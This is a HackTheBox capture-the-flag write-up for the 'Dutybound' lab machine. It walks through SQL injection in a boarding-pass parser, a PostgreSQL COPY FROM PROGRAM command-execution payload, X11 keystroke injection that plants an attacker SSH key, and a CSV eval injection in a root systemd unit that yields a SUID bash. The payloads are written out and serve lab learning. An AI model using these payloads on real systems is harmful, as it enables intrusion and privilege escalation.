---
title: "HackTheBox — Dutybound"
machine: "Dutybound"
image: /machines/dutybound.png
platform: "HackTheBox"
difficulty: "Medium"
os: "Linux (Ubuntu)"
season: "Season 12"
points: 30
date: "2026-10-24"
tags: ["linux", "postgresql", "sqli", "rce", "x11", "systemd", "privilege-escalation"]
summary: "A self-checkout kiosk app: a strict boarding-pass (BCBP) parser becomes a SQLi error oracle into PostgreSQL, pg_execute_server_program turns COPY FROM PROGRAM into RCE, an open X11 display pivots via keystroke injection, and a root systemd .path unit with an injectable eval gives root."
repo: "https://github.com/giuskywalkerxyz/htb-writeups-retired/tree/main/Dutybound"
---

## Overview

```
BCBP "airline use" field → PostgreSQL SQLi → airsnacks_app (pg_execute_server_program) →
COPY FROM PROGRAM → RCE as postgres → open X11 display :0 (XTEST keystroke injection) →
shell as dutyfree-kiosk (user) → group pos-ops writes duty-rates.csv →
systemd .path unit runs a root script with injectable eval → root
```

"AirSnacks Self-Checkout" — a kiosk web app. A strict boarding-pass (BCBP) parser becomes an
error oracle that lets you smuggle SQL into a PostgreSQL audit insert; the DB role is a member
of `pg_execute_server_program`, so `COPY FROM PROGRAM` is direct RCE. From there an open X11
display lets you inject keystrokes to pivot to another local user, whose group can write a CSV
that a root systemd path-unit feeds into a script with an injectable `eval`.

## 1. Recon

```
22/tcp   OpenSSH 8.9p1
80/tcp   nginx 1.18.0 → redirects to https://airsnacks.htb/
443/tcp  nginx 1.18.0 — AirSnacks Self-Checkout
```

Host `airsnacks.htb` (`dutyfree-kiosk7`). Without touching `/etc/hosts`:
`curl --resolve airsnacks.htb:443:<target> ...`.

## 2. Web enumeration

- Routes: `/browse`, `/cart/add`, `/checkout/boarding-pass/verify`, `/health`.
- Flow: `POST /cart/add {sku}` creates a session → `POST /checkout/boarding-pass/verify {raw}` takes a **BCBP** string.

## 3. Foothold — SQLi in the BCBP

The BCBP parser validates field by field, which makes it an **error oracle** for building a
minimally-valid pass. A valid skeleton is 58 mandatory bytes + a hex-sized variable field +
conditional items, ending in a free-text **"airline use"** field — that free text reaches the DB.

- `airline_use = "'"` → `500 DCS_ERR_INTERNAL`: the value lands unescaped in an
  `INSERT INTO bp_scan_audit ... VALUES (...,82,'A'')` (Python `%`-formatting, no escaping).
- **Error-based** extraction with `'||CAST((subquery) AS int)||'` reveals:
  `current_user = airsnacks_app`, PostgreSQL 18.6, db `airsnacks`, and crucially
  **membership of `pg_execute_server_program`**.

## 4. RCE as postgres — COPY FROM PROGRAM

`pg_execute_server_program` turns the SQLi into command execution. psycopg accepts **stacked
queries**, so break out with `x'); <statements>; --`:

```sql
DROP TABLE IF EXISTS o; CREATE TABLE o(l text);
COPY o(l) FROM PROGRAM 'echo <base64>|base64 -d|bash 2>&1;true';
```

Read the output back via the error-based channel. Gotchas learned on the box:

- `COPY FROM PROGRAM` **aborts the transaction on a non-zero exit** → always end with `;true`.
- Staging via base64 chunks: keep each chunk length a **multiple of 4** (per-chunk decode).
- The BCBP conditional field is ≤ 255 bytes → keep commands short / stage scripts to a file.

## 5. Lateral movement — X11 XTEST → dutyfree-kiosk

`postgres` can't read the kiosk's X cookie (`/tmp/serverauth.*`, mode 0600), but display `:0`
**accepts connections anyway** (access control is open), and Xlib + XTEST are present.

- `/etc/xdg/openbox/rc.xml` binds `C-A-t` → `xterm`, which opens **as dutyfree-kiosk**.
- A small Xlib script (staged in `/tmp`) connects to `:0`, sends **Ctrl+Alt+T**, types a command and Enter.
- The typed command appends an attacker key:
  `mkdir -p ~/.ssh; cat /tmp/k >> ~/.ssh/authorized_keys; chmod 600 ~/.ssh/authorized_keys`
  (the public key was written to `/tmp/k` earlier as postgres).
- `ssh -i id_dkiosk dutyfree-kiosk@<target>` → **user flag**. Groups include **`pos-ops`**.

## 6. Privilege escalation — systemd path unit + injectable eval

- `/opt/vrs/data/duty-rates.csv` is `root:pos-ops` and **group-writable** (so is its directory).
- `vrs-duty-apply.path` watches it (`PathModified`) → triggers `vrs-duty-apply.service`
  (oneshot) → runs `/opt/vrs/bin/apply-duty-rates.sh` **as root**.
- That script does `eval "${tax_class}=${duty_pct}"`, where `tax_class` is **column 1, unvalidated**
  (only columns 2/3 must be numeric).

Payload — first line injects, the rest are the original rows so the category check still passes:

```
x$(cp /bin/bash /tmp/rb;chmod 6755 /tmp/rb),1,1
SPIRITS,45,20
... (original rows) ...
```

The `$(...)` runs as root (empty output → `eval "x=1"` stays valid) → **SUID bash** at `/tmp/rb`
→ `/tmp/rb -p` → **root flag**.

## Lessons

- A strict format parser (BCBP) is a gift: field-by-field errors become an oracle to assemble a *valid* payload.
- `pg_execute_server_program` is direct RCE via `COPY FROM/TO PROGRAM` — remember `;true` (non-zero exit aborts the txn).
- An X display with open access control = **keystroke injection** (XTEST) to pivot between users on the same host.
- `eval` over an attacker-controlled field + a group-writable file + a systemd `.path` trigger = clean root.

## References

- thecybertrack.com writeup — chain outline; all payloads were built live.
